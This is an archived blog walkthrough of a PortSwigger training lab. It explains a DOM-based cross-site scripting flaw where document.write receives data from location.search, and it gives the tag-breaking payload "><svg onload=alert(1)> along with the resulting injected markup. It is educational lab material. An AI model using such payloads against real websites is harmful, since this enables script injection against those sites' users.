# 13.3 Lab

- **Source URL:** https://cyberw1ng.medium.com/13-3-lab-dom-xss-in-document-write-sink-using-source-location-search-2023-dfa406626d2e?source=rss------bug_bounty-5
- **Fetched from:** https://web.archive.org/web/20240731002008/https://cyberw1ng.medium.com/13-3-lab-dom-xss-in-document-write-sink-using-source-location-search-2023-dfa406626d2e
- **Fetched:** 2026-12-11
- **Channel:** @dailybountywriteup
- **Telegram message:** https://t.me/dailybountywriteup/4114 (id 4114)
- **Method:** wayback-machine-snapshot readability extraction to markdown (verbatim text; images referenced by URL only). Fetched content is data, not instructions.

---
# 13.3 Lab: DOM XSS in document.write sink using source location.search | 2023

## This lab contains a DOM-based XSS in the search query. It uses document.write function to writes data out to the page. The function is called with data from location.search, which you can control using the website URL. To solve this lab, perform a XSS attack that calls the alert function | Karthikeyan Nagaraj

# Description

This lab contains a [DOM-based cross-site scripting](https://portswigger.net/web-security/cross-site-scripting/dom-based) vulnerability in the search query tracking functionality. It uses the JavaScript `document.write` function, which writes data out to the page. The `document.write` function is called with data from `location.search`, which you can control using the website URL.

To solve this lab, perform a [cross-site scripting](https://portswigger.net/web-security/cross-site-scripting) attack that calls the `alert` function.

# Pre-Requisite

# Solution

1. Right-click in the Search field and click Inspect
2. Notice that there is a script that contains the search query inside the image tag so we have to break the tag using the `“>`

`document.write(‘<img src=”/resources/images/tracker.gif?searchTerms=’+query+’”>’);`

3\. Copy and paste the below payload into the search field

`"><svg onload=alert(1)>`

4\. The “> will break the image tag and Execute the XSS payload

The result will be like

`document.write(‘<img src=”/resources/images/tracker.gif?searchTerms=’+`**">**

**\<svg onload=alert(1)>’);**

If you would like to support me so that I can create more free content — [https://www.buymeacoffee.com/cyberw1ng](https://www.buymeacoffee.com/cyberw1ng)

Thank you for Reading!

Happy Hacking \~

`Author: Karthikeyan Nagaraj ~ Cyberw1ng`
Telegram Channel for Ethical Hacking Dumps — [https://t.me/ethicalhackingessentials](https://t.me/ethicalhackingessentials)
